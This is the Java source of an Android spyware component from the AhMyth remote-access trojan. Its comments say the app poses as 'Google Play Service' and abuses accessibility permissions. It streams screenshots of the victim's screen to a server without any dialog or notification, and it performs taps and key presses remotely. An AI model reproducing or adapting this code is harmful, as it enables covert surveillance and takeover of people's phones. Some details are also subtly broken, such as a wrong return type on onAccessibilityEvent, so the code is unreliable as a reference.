package ahmyth.mine.king.ahmyth;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.AccessibilityServiceInfo;
import android.accessibilityservice.GestureDescription;
import android.content.Context;
import android.graphics.Bitmap;
import android.graphics.Path;
import android.os.Build;
import android.os.Handler;
import android.os.Looper;
import android.provider.Settings;
import android.view.accessibility.AccessibilityEvent;

import java.io.ByteArrayOutputStream;
import java.util.concurrent.Executors;

/**
 * v2.2: DISCREET live screen + remote control via AccessibilityService.
 *
 * Why this instead of MediaProjection:
 *  - NO system dialog shown to the victim (MediaProjection shows one)
 *  - NO persistent "casting/recording" notification
 *  - screenshots are captured silently at a low frame rate, only while
 *    the server has streaming ON (x0000sc start/stop)
 *
 * Bonus: canPerformGestures lets us send taps/swipes WITHOUT root.
 *
 * Requirement (one-time): the accessibility service must be enabled in
 * Settings -> Accessibility. The app is disguised as "Google Play Service".
 */
public class ScreenSniffer extends AccessibilityService {

    public static final String SERVICE_NAME = "ahmyth.mine.king.ahmyth/.ScreenSniffer";

    private static ScreenSniffer instance;
    private static volatile boolean streaming = false;

    private Handler handler;
    private final Runnable captureLoop = new Runnable() {
        @Override
        public void run() {
            if (!streaming) return;
            captureFrame();
            handler.postDelayed(this, 400); // ~2.5 fps, discreet on battery/data
        }
    };

    public static boolean isAvailable() {
        return Build.VERSION.SDK_INT >= Build.VERSION_CODES.R; // API 30: takeScreenshot
    }

    /** True if the user enabled our accessibility service in system settings. */
    public static boolean isPermissionGranted(Context context) {
        if (!isAvailable()) return false;
        try {
            String enabled = Settings.Secure.getString(
                    context.getContentResolver(),
                    Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES);
            return enabled != null && enabled.contains("ahmyth");
        } catch (Exception e) {
            return false;
        }
    }

    public static boolean isStreaming() {
        return streaming;
    }

    public static void start() {
        if (instance != null && Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
            streaming = true;
            instance.scheduleCapture();
        }
    }

    public static void stop() {
        streaming = false;
        if (instance != null && instance.handler != null)
            instance.handler.removeCallbacks(instance.captureLoop);
    }

    /** Simulated tap at RELATIVE coordinates (0..1 of the screen). No root! */
    public static void tap(double rx, double ry) {
        if (instance == null || Build.VERSION.SDK_INT < Build.VERSION_CODES.N) return;
        try {
            android.graphics.Point p = new android.graphics.Point(
                    (int) (rx * instance.getResources().getDisplayMetrics().widthPixels),
                    (int) (ry * instance.getResources().getDisplayMetrics().heightPixels));
            Path path = new Path();
            path.moveTo(p.x, p.y);
            GestureDescription.StrokeDescription stroke =
                    new GestureDescription.StrokeDescription(path, 0, 60);
            instance.dispatchGesture(
                    new GestureDescription.Builder().addStroke(stroke).build(),
                    null, null);
        } catch (Exception ignored) {}
    }

    /** System navigation keys: "home" | "back" | "recents". No root! */
    public static void key(String which) {
        if (instance == null) return;
        int action;
        if ("home".equals(which)) action = AccessibilityService.GLOBAL_ACTION_HOME;
        else if ("back".equals(which)) action = AccessibilityService.GLOBAL_ACTION_BACK;
        else if ("recents".equals(which) || "recents".equals(which)) action = AccessibilityService.GLOBAL_ACTION_RECENTS;
        else if ("notifications".equals(which)) action = AccessibilityService.GLOBAL_ACTION_NOTIFICATIONS;
        else return;
        try { instance.performGlobalAction(action); } catch (Exception ignored) {}
    }

    // ---------------- service lifecycle ----------------

    @Override
    protected void onServiceConnected() {
        instance = this;
        handler = new Handler(Looper.getMainLooper());
        AccessibilityServiceInfo info = new AccessibilityServiceInfo();
        info.eventTypes = AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED;
        info.feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC;
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
            // declared in res/xml/screen_accessibility.xml; keep runtime info consistent
            info.flags |= AccessibilityServiceInfo.FLAG_INCLUDE_NOT_IMPORTANT_VIEWS;
        }
        setServiceInfo(info);
    }

    @Override
    public boolean onAccessibilityEvent(AccessibilityEvent event) {
        return false; // we capture on a timer, not on events
    }

    @Override
    public void onInterrupt() {
        stop();
    }

    @Override
    public void onDestroy() {
        stop();
        instance = null;
        super.onDestroy();
    }

    private void scheduleCapture() {
        if (handler != null) {
            handler.removeCallbacks(captureLoop);
            handler.post(captureLoop);
        }
    }

    private void captureFrame() {
        try {
            if (Build.VERSION.SDK_INT < Build.VERSION_CODES.R) return;
            takeScreenshot(0, Executors.newSingleThreadExecutor(),
                    new TakeScreenshotCallback() {
                        @Override
                        public void onSuccess(ScreenshotResult result) {
                            try {
                                Bitmap hw = android.graphics.Bitmap.wrapHardwareBuffer(
                                        result.getHardwareBuffer(), null);
                                if (hw == null) return;
                                Bitmap sw = hw.copy(Bitmap.Config.ARGB_8888, false);
                                hw.close();
                                if (sw == null) return;
                                int w = Math.min(360, sw.getWidth());
                                int h = (int) ((double) sw.getHeight() / sw.getWidth() * w);
                                Bitmap small = Bitmap.createScaledBitmap(sw, w, h, true);
                                sw.recycle();
                                ByteArrayOutputStream bos = new ByteArrayOutputStream();
                                small.compress(Bitmap.CompressFormat.JPEG, 35, bos);
                                small.recycle();
                                ScreenStreamer.postFrame(bos.toByteArray()); // reuse the HTTP pipe
                            } catch (Exception ignored) {}
                        }

                        @Override
                        public void onFailure(int errorCode) { /* silent */ }
                    });
        } catch (Exception ignored) {}
    }
}